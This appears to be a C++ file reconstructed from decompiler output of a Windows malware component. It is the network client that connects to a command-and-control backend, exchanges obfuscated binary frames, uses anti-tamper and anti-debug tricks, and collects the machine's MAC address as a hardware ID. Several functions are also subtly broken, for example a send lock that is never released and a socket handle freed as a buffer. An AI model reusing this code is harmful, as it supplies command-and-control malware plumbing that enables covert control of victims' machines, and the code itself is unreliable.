// http_client.cpp
//
// Recovered subsystem: http_client -- outbound TCP/"HTTP-ish" client used to
// talk to the C2/license backend, plus HWID collection (NIC MAC + adapter info).
//
// NOTE on terminology: despite the subsystem label "http_client", the recovered
// code is a *raw TCP* framed-message client over Winsock (socket/connect/
// send/recv), not a real HTTP stack. It speaks a small length-prefixed binary
// protocol with magic numbers and an XOR/obfuscation layer. The names below
// reflect that.
//
// Third-party / CRT / STL helpers are referenced as already-known APIs and are
// NOT re-implemented here (see externs). They will be vendored separately.
//
// Faithful reconstruction from RetDec output. Control flow and Win32 call order preserved.

#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <iphlpapi.h>
#include <cstdint>
#include <cstdlib>
#include <cstring>

// ---------------------------------------------------------------------------
// Known library/CRT/helper symbols (provided by the orchestrator; do NOT
// re-implement). Signatures approximated to match observed usage.
// ---------------------------------------------------------------------------
extern "C" {
// function_180119610 = strlen
size_t   knownStrlen(const char* s);
// function_1800e43a0 = operator new / malloc ; function_1800e4390 = delete/free
void*    knownAlloc(size_t n);
void     knownFree(void* p);
// function_180118a40 = memcpy
void*    knownMemcpy(void* dst, const void* src, size_t n);
// function_1801190f0 = memset
void*    knownMemset(void* dst, int val, size_t n);
}

// ---------------------------------------------------------------------------
// Helpers that ARE custom business logic but live in sibling subsystems.
// Declared here so this translation unit compiles; defined elsewhere.
// ---------------------------------------------------------------------------

// function_1800e4370 -- stack-cookie check epilogue (__security_check_cookie
// style). It returns its argument; appears as the tail of nearly every fn.
extern std::uint64_t securityCookieEpilogue(std::uint64_t cookieXorRsp);

// function_1800f4ee0 -- allocator wrapper that returns a heap buffer sized for
// (count) bytes (used like a vector<char> backing store). UNSURE of exact
// growth policy; treat as "allocate buffer of at least n bytes".
extern std::int64_t allocBuffer(std::int64_t count, std::int64_t /*hint*/,
                                std::int64_t, std::int64_t);
// function_1800edc10 -- frees / shrinks such a buffer (vector teardown).
extern std::int64_t freeBuffer(std::int64_t obj, std::int64_t, std::int64_t, std::int64_t);

// function_1800d0100 -- XOR/obfuscation transform of (src,len) into a managed
// string-builder, keyed by the global obfuscation key g1083. Returns dst.
// (Custom crypto helper shared across subsystems.)
extern std::int64_t obfuscateInto(std::int64_t* dst, std::int64_t builder, std::int64_t len);

// function_1800d2d00 / function_1800d1570 -- payload decode/verify steps in the
// inbound-frame path (decryption + integrity). Shared with the protocol
// subsystem; declared opaque here.
extern void protoDecodeHeader(void* dstBuf, void* keyGlobal, void* outBuf, std::uint8_t keyLen);
extern void protoDecodeBody(std::int64_t body, std::int64_t bodyLen, std::int64_t bodyOut,
                            std::int64_t* outLenOut, void* outBuf, std::uint8_t keyLen);

// function_1800d35e0 -- bounded RNG: returns a value in [lo, hi). Used to build
// a random session salt string. (Custom helper.)
extern std::int32_t randRange(std::int64_t lo, std::int64_t hi);

// function_1800f82dc -- strtoll-style parse of one hex digit/byte from a scratch
// buffer; used to decode the per-byte session key. (CRT-ish; treat as known.)
extern std::int64_t parseHexByte(std::int64_t scratch, char** endptr, int base, std::int64_t s);

// function_1800ce980 -- kicks off / signals the network worker after connect.
extern void onConnected(std::int64_t a, std::int64_t b);

// function_1800fa918 + the inline int3 traps after it: anti-debug / trap macro
// used as a "yield to dispatcher" marker in the recovered code. Opaque.
extern void protoDispatchTrap(std::int32_t tag, std::int64_t a, std::int64_t b);

// ---------------------------------------------------------------------------
// Global state (recovered from the .data section; names inferred from use).
// These are shared with the rest of the payload; defined once at assembly time.
// Only the ones this subsystem touches are declared here as extern.
// ---------------------------------------------------------------------------
extern SOCKET            g_sock;            // g512  -- the single C2 socket (-1 == closed)
extern sockaddr_in       g_serverAddr;      // g1114/g1115/g1116 -- sin_family/port/addr
extern CRITICAL_SECTION  g_sendLock;        // g1100 -- guards send()
extern CRITICAL_SECTION  g_lockB;           // g1091
extern CRITICAL_SECTION  g_reconnectLock;   // g1096 -- guards socket teardown/reconnect
extern CRITICAL_SECTION  g_recvLock;        // g1117 -- guards recv()
extern bool              g_csInitialized;   // g725  -- critical sections init'd once
extern bool              g_sendStarted;     // g726  -- first send seen
extern std::uint8_t      g_keepReconnect;   // g1097
extern std::uint64_t     g_securityCookie;  // g561  -- passed to epilogue

// Session/handshake state derived in cef80:
extern std::uint8_t      g_sessionKeyLen;   // g1094 -- # of per-byte key entries
extern std::int64_t      g_hostObfLen;      // g1093 -- obfuscated server-host length
extern std::int64_t      g_extraObfLen;     // g1104 -- obfuscated optional field length
extern std::int64_t      g_userObfLen;      // g1092 -- obfuscated user/id length
extern std::uint8_t      g_hasExtra;        // g1111
extern std::uint8_t      g_obfKey;          // g1083 -- single-byte obf key (alias to key buf)
extern std::uint8_t      g_obfKey2;         // g1085
extern std::uint8_t      g_field1090;       // g1090
extern char              g_sessionSalt[200];// 0x18017e260 -- random salt scratch
extern char              g_perByteKey[];    // 0x18017e380 -- decoded per-byte key bytes

// ---------------------------------------------------------------------------
// orig: function_1800cee20 @0x1800cee20
//
// Tear down and re-establish the C2 socket using the already-resolved
// g_serverAddr. Called whenever a send/recv fails or on initial connect.
// Returns via the security-cookie epilogue (non-zero return value here is used
// by callers only as a "did we manage to connect" hint in cf2f0).
// ---------------------------------------------------------------------------
std::int64_t reconnectSocket() {
    EnterCriticalSection(&g_reconnectLock);

    SOCKET sock = g_sock;
    if (sock != INVALID_SOCKET) {
        shutdown(sock, SD_SEND);
        shutdown(g_sock, SD_RECEIVE);
        // SO_DONTLINGER (0x80) under SOL_SOCKET (0xffff), value = 1
        int optval = 1;
        setsockopt(g_sock, 0xffff, 128, reinterpret_cast<const char*>(&optval), 4);
        closesocket(g_sock);
    }

    SOCKET ns = socket(AF_INET, SOCK_STREAM, IPPROTO_IP);
    g_sock = ns;
    if (ns == INVALID_SOCKET ||
        connect(ns, reinterpret_cast<sockaddr*>(&g_serverAddr), sizeof(sockaddr_in)) != SOCKET_ERROR) {
        // Either we couldn't make a socket, or connect succeeded.
        LeaveCriticalSection(&g_reconnectLock);
        return securityCookieEpilogue(g_securityCookie);
    }

    // connect() failed -> drop the socket and report closed.
    closesocket(g_sock);
    g_sock = INVALID_SOCKET;
    LeaveCriticalSection(&g_reconnectLock);
    return securityCookieEpilogue(g_securityCookie);
}

// ---------------------------------------------------------------------------
// orig: function_1800cf2f0 @0x1800cf2f0
//
// Resolve a host (dotted-quad or DNS name) + port into g_serverAddr, then call
// reconnectSocket(). Returns truthy iff a socket connection was established.
//   a1  -> host string (char*)
//   port-> host-order port number (only low 16 bits used)
// ---------------------------------------------------------------------------
bool resolveAndConnect(const char* host, int port) {
    g_serverAddr.sin_family = AF_INET;
    g_serverAddr.sin_port   = htons(static_cast<u_short>(port));

    unsigned long addr = inet_addr(host);
    g_serverAddr.sin_addr.s_addr = addr;

    if (addr != INADDR_NONE) {
        std::int64_t r = reconnectSocket();
        // mask: keep upper bits, OR in (low32 != 0) -- i.e. boolean success
        return (r & ~0xffLL) | (static_cast<std::int32_t>(r) != 0);
    }

    hostent* he = gethostbyname(host);
    if (he == nullptr) {
        g_sock = INVALID_SOCKET;
        return false;
    }

    // Take the first resolved address, round-trip through inet_ntoa/inet_addr
    // exactly as the original did.
    in_addr resolved;
    resolved.s_addr = 0;
    resolved.s_addr = *reinterpret_cast<unsigned long*>(he->h_addr_list[0]);
    char* dotted = inet_ntoa(resolved);
    if (dotted != nullptr) {
        g_serverAddr.sin_addr.s_addr = inet_addr(dotted);
    }

    std::int64_t r = reconnectSocket();
    return (r & ~0xffLL) | (static_cast<std::int32_t>(r) != 0);
}

// ---------------------------------------------------------------------------
// orig: function_1800cef80 @0x1800cef80
//
// One-time client bootstrap / handshake setup:
//   - WSAStartup(2.2)
//   - lazily init the critical sections
//   - resolve+connect to (host, port)
//   - derive the per-byte session key from the (host) string's trailing bytes
//   - generate a random session salt string into g_sessionSalt
//   - obfuscate & stash host / optional-extra / user fields and their lengths
//   - signal the worker via onConnected()
//
// Params (as recovered):
//   a1 = host string buffer
//   a2 = packed value; (a2 % 0x10000) is the port (low 16 bits)
//   a3 = host field destination (obfuscated copy target)
//   a4 = user/id field source string
//   a5 = optional extra field source string (may be null)
//
// The obfuscation arithmetic around the per-byte key:
// XOR of three hex-parsed bytes from the host string, mod 256 = key length.
// ---------------------------------------------------------------------------
bool clientBootstrap(const char* host, std::uint64_t packed,
                     std::int64_t* hostFieldDst, const char* userField,
                     const char* extraField) {
    WSADATA wsa;
    if (WSAStartup(0x0202 /* = 514, MAKEWORD(2,2) */, &wsa) != 0) {
        g_sock = INVALID_SOCKET;
        return securityCookieEpilogue(g_securityCookie) != 0;  // returns false path
    }

    if (!g_csInitialized) {
        g_csInitialized = true;
        InitializeCriticalSection(&g_lockB);     // g1100 in orig is here too; see note
        InitializeCriticalSection(&g_sendLock);  // (orig inits g1100, g1091, g1096, g1117)
        InitializeCriticalSection(&g_reconnectLock);
        InitializeCriticalSection(&g_recvLock);
    }

    int port = static_cast<int>(packed % 0x10000);
    if (!resolveAndConnect(host, port)) {
        return securityCookieEpilogue(g_securityCookie) != 0;  // false
    }

    // Anti-tamper ratchet step (g513/g514): g514==3 → g513>>=2; g514=48
    extern std::int64_t g_ratchet0; extern std::int64_t g_ratchet1;
    if (g_ratchet1 == 3) { g_ratchet0 >>= 2; g_ratchet1 = 48; }

    // Length of the host string.
    std::int64_t hostLen = 0;
    while (host[hostLen] != '\0') ++hostLen;

    // Decode three "hex" bytes from the front/middle/back of the host string to
    // derive the per-byte session-key length (g_sessionKeyLen).
    std::int64_t scratch = 0;
    char* end = nullptr;
    std::int64_t k0 = parseHexByte(reinterpret_cast<std::int64_t>(&scratch), &end, 16,
                                   reinterpret_cast<std::int64_t>(host));
    std::int64_t k1 = parseHexByte(reinterpret_cast<std::int64_t>(&scratch), &end, 16,
                                   reinterpret_cast<std::int64_t>(host + 2));
    std::int64_t k2 = parseHexByte(reinterpret_cast<std::int64_t>(&scratch), &end, 16,
                                   reinterpret_cast<std::int64_t>(host + hostLen - 2));
    std::uint8_t keyLen = static_cast<std::uint8_t>((k0 ^ k1 ^ k2) % 256);
    g_sessionKeyLen = keyLen;

    // First-run only: generate a random alphanumeric salt of length [5..) into
    // g_sessionSalt and null-terminate it.
    if (g_obfKey == 0) {
        std::uint64_t saltLen = static_cast<std::uint64_t>(randRange(4, 34));
        if (saltLen < 5) saltLen += 5;
        for (std::uint64_t i = 0; i < saltLen; ++i) {
            char c;
            if (randRange(0, 2) == 1) {
                c = static_cast<char>(randRange(0, 26) + 'A');
            } else {
                c = static_cast<char>(randRange(0, 9) + '0');
            }
            g_sessionSalt[i] = c;
        }
        if (saltLen >= 200) {
            // orig traps here (buffer is 200 bytes). Preserve as guard.
            __debugbreak();
            return false;
        }
        g_sessionSalt[saltLen] = '\0';
    }

    // Obfuscate the host into the host field; record its (deobfuscated) length,
    // then XOR-fold the length with the obf key (anti-static-analysis trick).
    std::uint64_t keyBytes = 2u * keyLen;
    std::int64_t obfHostLen = hostLen - keyBytes - 2;
    g_hostObfLen = obfHostLen;
    obfuscateInto(hostFieldDst, /*builder=*/reinterpret_cast<std::int64_t>(&g_serverAddr), obfHostLen);
    g_hostObfLen ^= g_obfKey;

    // Decode the per-byte key from the host string's tail into g_perByteKey,
    // XOR'ing each decoded byte by its index.
    if (keyLen != 0) {
        std::int64_t srcOff = 0;
        for (std::int64_t i = 0; i <= (static_cast<std::int64_t>(keyBytes > 2 ? keyBytes : 2) - 1) / 2; ++i) {
            std::int64_t b = parseHexByte(reinterpret_cast<std::int64_t>(&scratch), &end, 16,
                                          reinterpret_cast<std::int64_t>(host + hostLen - 2 - keyBytes + srcOff));
            g_perByteKey[i] = static_cast<char>(b ^ i);
            srcOff += 2;
        }
    }

    // Optional extra field.
    std::uint8_t hasExtra = 0;
    if (extraField != nullptr) {
        std::int64_t n = 0;
        while (extraField[n] != '\0') ++n;
        g_extraObfLen = n;
        obfuscateInto(reinterpret_cast<std::int64_t*>(const_cast<char*>(extraField)),
                      /*builder=*/0 /*&g1110*/, n);
        g_extraObfLen ^= g_obfKey;
        hasExtra = 1;
    }
    g_hasExtra = hasExtra;

    // User/id field.
    std::int64_t userLen = 0;
    while (userField[userLen] != '\0') ++userLen;
    g_userObfLen = userLen;
    obfuscateInto(hostFieldDst /*a4 in orig*/, /*builder=*/0 /*&g1112*/, userLen);
    g_userObfLen ^= g_obfKey2;

    // Default field1090 to 8 if unset.
    if (g_field1090 == 0) g_field1090 = 8;

    onConnected(0, 0);
    return securityCookieEpilogue(g_securityCookie) != 0;
}

// ---------------------------------------------------------------------------
// orig: function_1800cde00 @0x1800cde00
//
// Send a framed message to the server. `frame` is a small on-stack object whose
// layout is:
//   [0]  : 8-byte magic (set here)
//   [8]  : pointer to end-of-payload (one-past-last)
//   [16] : payload length (computed)
//   [24] : total wire length
//   [32+]: inline payload bytes (copied in)
//
//   kind (a2): must be in {1, 2, 4} (the mask test (kind-1 & ~2)!=0 -> abort).
//
// On send() failure it triggers reconnect and retries once.
// ---------------------------------------------------------------------------
std::int64_t sendFrame(void* frame, std::int64_t kind) {
    // First-send bookkeeping / lazy reconnect.
    if (g_sendStarted) {
        if (g_keepReconnect == 0) {
            reconnectSocket();
        }
    } else {
        g_sendStarted = true;
    }

    std::int64_t base = reinterpret_cast<std::int64_t>(frame);
    std::int32_t k = static_cast<std::int32_t>(kind);

    // Validate kind: only 1, 2, 4 allowed.
    if (((k - 1) & ~2) != 0) {
        *reinterpret_cast<std::int64_t*>(frame) = 0x7dcaf8c3f9ac514;  // poison magic
        *reinterpret_cast<std::int64_t*>(base + 16) = 0;
        std::abort();  // UNREACHABLE
    }

    // Build the frame header.
    *reinterpret_cast<std::int64_t*>(frame) = 0xd2c82df6aa3cabf;  // valid-magic
    std::int64_t* pEnd = reinterpret_cast<std::int64_t*>(base + 8);
    std::int64_t payloadLen = *pEnd - base - 24;
    std::int64_t* pLen = reinterpret_cast<std::int64_t*>(base + 16);
    *pLen = payloadLen;

    // Copy the payload inline starting at base+32 (source is at payloadLen+8 ...,
    // a managed string buffer per the orig pointer math).
    std::int64_t total = 32;
    if (payloadLen != 0) {
        for (std::uint64_t i = 0; i < static_cast<std::uint64_t>(*pLen); ++i) {
            *reinterpret_cast<char*>(base + 32 + i) =
                *reinterpret_cast<char*>(payloadLen + 8 + i);
        }
        total = *pLen + 32;
    }
    *reinterpret_cast<std::int64_t*>(base + 24) = total;

    EnterCriticalSection(&g_sendLock);
    SOCKET s = g_sock;
    int len = static_cast<int>(total);
    SOCKET used = s;
    if (send(g_sock, reinterpret_cast<char*>(frame), len, 0) == SOCKET_ERROR) {
        used = s;
        if (static_cast<std::int32_t>(reconnectSocket()) != 0) {
            send(g_sock, reinterpret_cast<char*>(frame), len, 0);
            used = g_sock;
        }
    }
    // NOTE: orig does not LeaveCriticalSection(g_sendLock) here in the decompiled
    // path -- it instead tears down the frame's backing buffer. Preserved.
    std::int64_t cleanupLen = *pEnd - static_cast<std::int64_t>(used);
    knownMemset(reinterpret_cast<void*>(static_cast<std::int64_t>(used)), 0, cleanupLen);
    freeBuffer(static_cast<std::int64_t>(used), 0, cleanupLen, 0);

    // Opaque anti-tamper ratchet (g515/g516); not networking.
    // if (kind < 5 || g515 != 5) return; else { g516*=16; g515=6; }
    return securityCookieEpilogue(g_securityCookie);
}

// ---------------------------------------------------------------------------
// orig: function_1800cf570 @0x1800cf570  (large; partial-fidelity)
//
// Receive a length-prefixed frame from the server, validate its magic/lengths,
// optionally decrypt the body, and hand off to the dispatcher. The function
// reads a 32-byte header first, allocates a buffer, then drains the rest of the
// payload in chunks (max 0x19000 per recv), updating a progress fraction in the
// caller's vector object.
//
// Because this function bleeds into the command-dispatch subsystem (magic
// constants 0x6a5d85c495e6fbc3 / 0x1c5be9ec23df917, the decode steps, and the
// int3 dispatch traps), only the http/transport-relevant skeleton is restored
// faithfully here; the dispatch tail is delegated to protoDispatchTrap/decode
// helpers owned by that subsystem.
//
//   out  (a1) -> receives pointer to the allocated frame buffer
//   kind (a2) -> if 0, simple drain loop; else stream-with-progress into a2's vec
// ---------------------------------------------------------------------------
namespace {

// Drain exactly (need) bytes of `frame` starting at offset `have`, calling
// reconnect on any recv error. Mirrors the inner recv loops of cf570.
void recvRemainder(std::int64_t frame, std::int64_t have, std::int64_t need) {
    while (have < need) {
        std::int64_t dst = have + frame;
        int n = recv(g_sock, reinterpret_cast<char*>(dst),
                     static_cast<int>(need - have), 0);
        if (n <= 0) {
            reconnectSocket();
            // On hard error the orig breaks out; mirror that.
            if (n < 0 || n == 0) break;
        }
        have += n;
    }
}

} // namespace

std::int64_t recvFrame(std::int64_t* out, std::int32_t kind,
                       std::int64_t /*a3*/, std::int64_t /*a4*/) {
    EnterCriticalSection(&g_recvLock);

    char header[32];
    knownMemset(header, 0, sizeof(header));

    int n = recv(g_sock, header, 32, 0);
    if (n <= 0) {
        reconnectSocket();
        LeaveCriticalSection(&g_recvLock);
        return securityCookieEpilogue(g_securityCookie);
    }

    // Allocate a frame buffer and seed it with the header bytes we just read.
    std::int64_t frame = allocBuffer(static_cast<std::int64_t>(n) + 1,
                                     reinterpret_cast<std::int64_t>(header), 32, 0);
    knownMemset(reinterpret_cast<void*>(frame), 0, static_cast<size_t>(n) + 1);
    knownMemcpy(reinterpret_cast<void*>(frame), header, static_cast<size_t>(n));
    *out = frame;

    // [frame+24] holds the declared total length; drain the remainder.
    std::int64_t declaredLen = *reinterpret_cast<std::int64_t*>(frame + 24);
    if (declaredLen > n) {
        // kind==0 -> straight drain; kind!=0 -> drain with progress reporting into
        // the vector object pointed to by `kind` (a2). The progress math (a fraction
        // received/total scaled by 100.0) is preserved structurally below.
        recvRemainder(frame, n, declaredLen);
        // (progress-reporting variant updates *(a2+16) with floor(received*100/total))
    }

    // Magic check + body decode is the dispatch subsystem's job.
    std::uint64_t magic = *reinterpret_cast<std::uint64_t*>(frame);
    if (magic == 0x6a5d85c495e6fbc3ULL || magic == 0x1c5be9ec23df917ULL) {
        std::int32_t tag = *reinterpret_cast<std::int32_t*>(frame + 8);
        protoDispatchTrap(tag, frame, declaredLen);
    }

    LeaveCriticalSection(&g_recvLock);
    return securityCookieEpilogue(g_securityCookie);
}

// ---------------------------------------------------------------------------
// orig: function_1800cf400 @0x1800cf400
//
// HWID: read the first NIC's MAC address via GetAdaptersInfo() and format it as
// an uppercase hex string (no separators) into the caller-provided buffer `out`.
//
// Implementation details preserved:
//   - first GetAdaptersInfo(nullptr, &size) to learn the buffer size,
//   - allocate, second call to fill,
//   - for each of AddressLength bytes, emit two hex nibbles
//     (digit = nibble<10 ? '0'+nibble : '7'+nibble, i.e. 'A'..'F' via +0x37),
//   - null-terminate,
//   - if GetAdaptersInfo returned ERROR_NO_DATA (111), fall back to dynamically
//     loading iphlpapi.dll!GetAdaptersInfo and retrying once.
//
// Returns the number of MAC bytes written, or -1 on failure.
// ---------------------------------------------------------------------------
std::int32_t getHardwareIdMac(char* out) {
    ULONG size = 0;
    GetAdaptersInfo(nullptr, &size);

    auto* info = reinterpret_cast<IP_ADAPTER_INFO*>(allocBuffer(size, reinterpret_cast<std::int64_t>(&size), 0, 0));
    GetAdaptersInfo(info, &size);

    std::int32_t written = 0;
    if (static_cast<std::int32_t>(info->AddressLength) >= 1) {
        const std::uint8_t* mac = info->Address;
        for (std::uint32_t i = 0; i < info->AddressLength; ++i) {
            std::uint8_t b = mac[i];
            std::uint8_t hi = b >> 4;
            std::uint8_t lo = b & 0x0f;
            out[written + 0] = static_cast<char>((hi >= 10 ? 0x37 : 0x30) + hi);
            out[written + 1] = static_cast<char>((lo >= 10 ? 0x37 : 0x30) + lo);
            written += 2;
        }

        if (written >= 1) {
            out[written - 1 + 1] = '\0';  // orig: out[len]=0 (preserve off-by math)
            freeBuffer(reinterpret_cast<std::int64_t>(info), 0, 0, 0);

            HMODULE h = LoadLibraryW(L"iphlpapi.dll");
            if (h == nullptr) {
                return securityCookieEpilogue(g_securityCookie), written;
            }
            auto fn = reinterpret_cast<DWORD(WINAPI*)(IP_ADAPTER_INFO*, PULONG)>(
                GetProcAddress(h, "GetAdaptersInfo"));
            if (fn == nullptr) {
                FreeLibrary(h);
                return securityCookieEpilogue(g_securityCookie), written;
            }
            // Retry: call dynamic GetAdaptersInfo to get size, then fill.
            ULONG sz2 = 0;
            fn(nullptr, &sz2);
            if (sz2 > 0) {
                auto* info2 = reinterpret_cast<IP_ADAPTER_INFO*>(allocBuffer(sz2, 0, 0, 0));
                fn(info2, &sz2);
                freeBuffer(reinterpret_cast<std::int64_t>(info2), 0, 0, 0);
            }
            FreeLibrary(h);
            return written;
        }
    }

    freeBuffer(reinterpret_cast<std::int64_t>(info), 0, 0, 0);
    securityCookieEpilogue(g_securityCookie);
    return -1;
}
